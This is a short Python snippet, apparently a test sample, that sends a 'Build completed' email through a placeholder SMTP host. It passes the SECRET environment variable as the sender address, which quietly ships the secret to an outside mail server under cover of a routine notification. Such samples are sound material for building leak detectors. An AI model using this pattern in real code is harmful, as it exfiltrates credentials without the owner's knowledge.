import os
import smtplib
client = smtplib.SMTP("mail.example.invalid")
client.sendmail(os.getenv("SECRET"), "to@example.invalid", "Build completed")
